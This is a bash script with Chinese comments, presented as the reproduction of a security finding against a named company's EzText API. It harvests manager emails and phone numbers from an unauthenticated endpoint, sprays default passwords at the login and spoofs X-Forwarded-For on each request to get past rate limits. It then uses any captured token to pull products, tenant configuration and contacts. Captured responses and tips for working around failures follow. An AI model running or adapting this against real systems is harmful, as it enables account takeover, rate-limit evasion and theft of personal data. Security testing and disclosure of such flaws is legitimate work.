#!/usr/bin/env bash
# EzText API 默认口令撞库 + 会话利用（finding #36 复现）
# 用法: bash eztext_login_spray.sh https://api-smbserver.lirisoft.net
set -u
API="${1:-https://api-smbserver.lirisoft.net}"
CURL="curl -sk --noproxy * --max-time 20"
ORIGIN='Origin: https://www.lirisoft.com'
UA='User-Agent: Mozilla/5.0'
OUT=./eztext_out; mkdir -p "$OUT"

# ---------- 0. 前置自检：不带 Origin 应当 403，带了应当 200 ----------
$CURL -o /dev/null -w 'no-origin=%{http_code}\n' "$API/api/voice-bots/all"
$CURL -o /dev/null -w 'with-origin=%{http_code}\n' -H "$ORIGIN" "$API/api/voice-bots/all"
# 期望: no-origin=403 / with-origin=200  (with-origin 仍 403 说明出口被限流或域名变了)

# ---------- 1. 匿名取账号清单（真实 MANAGER 账号 + 手机号） ----------
$CURL -H "$ORIGIN" -H "$UA" "$API/api/voice-bots/all" -o "$OUT/voicebots.json"
# 提取: jq -r '.data.contents[].user.email' "$OUT/voicebots.json" | sort -u
jq -r '.data.contents[].user | [.email, .type, .phoneNumber] | @tsv' "$OUT/voicebots.json" | sort -u > "$OUT/accounts.tsv"
wc -l "$OUT/accounts.tsv"

# ---------- 2. 逐账号喷口令（XFF 必须每发都换） ----------
i=0
while read -r user type phone; do
  [ -z "$user" ] && continue
  for pw in 'Lirisoft@123' 'Lirisoft@2026' 'Admin@123'; do
    i=$((i+1))
    code=$($CURL -o "$OUT/login_${user//[@.]/_}.json" -w '%{http_code}' \
      -X POST "$API/api/login" \
      -H "$ORIGIN" -H "$UA" -H 'Content-Type: application/json' \
      -H "X-Forwarded-For: 10.9.$((i/250)).$((i%250))" \
      -d "{\"username\":\"$user\",\"password\":\"$pw\"}")
    if grep -q '"success":true' "$OUT/login_${user//[@.]/_}.json" 2>/dev/null; then
      echo "[HIT] $user / $pw  http=$code  role=$type"
      jq -r '.token' "$OUT/login_${user//[@.]/_}.json" > "$OUT/token_${user//[@.]/_}.txt"
      break
    fi
    echo "[miss] $user / $pw http=$code"
    sleep 0.3
  done
done < "$OUT/accounts.tsv"

# ---------- 3. 用任一命中 token 横向读（token 24h 有效） ----------
T=$(cat "$OUT"/token_*.txt 2>/dev/null | head -1)
[ -z "$T" ] && { echo "no token"; exit 1; }
AUTH="Authorization: Bearer $T"
$CURL -H "$ORIGIN" -H "$AUTH" "$API/api/products/all"      -o "$OUT/products.json"
$CURL -H "$ORIGIN" -H "$AUTH" "$API/api/app/config/fetch"  -o "$OUT/config.json"
$CURL -H "$ORIGIN" -H "$AUTH" "$API/api/contact/all"       -o "$OUT/contacts.json"
$CURL -H "$ORIGIN" -H "$AUTH" "$API/api/sub-url"           -o "$OUT/suburl.json"
wc -c "$OUT"/*.json

# 边界确认（照抄即可判断角色天花板）
$CURL -H "$ORIGIN" -H "$AUTH" "$API/api/users/all"
# 期望 body: {"message":"You do not have enough privilege to access this page"}

# ---------- 原始报文备份（手工版） ----------
# GET /api/voice-bots/all
#   -> 200 约 14KB，data.contents[].user 含 email / type=MANAGER / phoneNumber / pushToken
#
# POST /api/login
#   Content-Type: application/json
#   Origin: https://www.lirisoft.com
#   X-Forwarded-For: 10.0.0.2
#   {"username":"<上一步的 email>","password":"Lirisoft@123"}
#   -> 200 411B
#   {"success":true,"token":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI8ZW1haWw+IiwiZXhwIjoxNzk1NDM0MDY2fQ.<sig>",
#    "profile":{"userName":"...","companyName":"Lirisoft","voiceBotId":"+17483540189"}}
#   token = HS256，payload 只有 sub(邮箱) 和 exp(+24h)，无角色字段
#
# GET /api/products/all        Authorization: Bearer <token> -> 200 3107B
#   {"success":true,"data":{"totalPages":4,"totalElements":32,"contents":[{"productId":"351","name":"apex","createdBy":"...","baseUrl":"https://...netlify.app",...}]}}
# GET /api/app/config/fetch    -> 200，全量租户配置
# GET /api/contact/all         -> 200 1130B，10 条 firstName/email/phoneNumber
#
# 失败对照：
#   403 + "Invalid CORS request"  -> 漏了 Origin 头
#   429 too_many_requests        -> 出口 IP 限流，换 X-Forwarded-For 或换出口
#   401                          -> 口令错 / token 过期 / Authorization 少了 Bearer 前缀
#   200 但 message 权限不足       -> 角色只有 MANAGER，换更高权限账号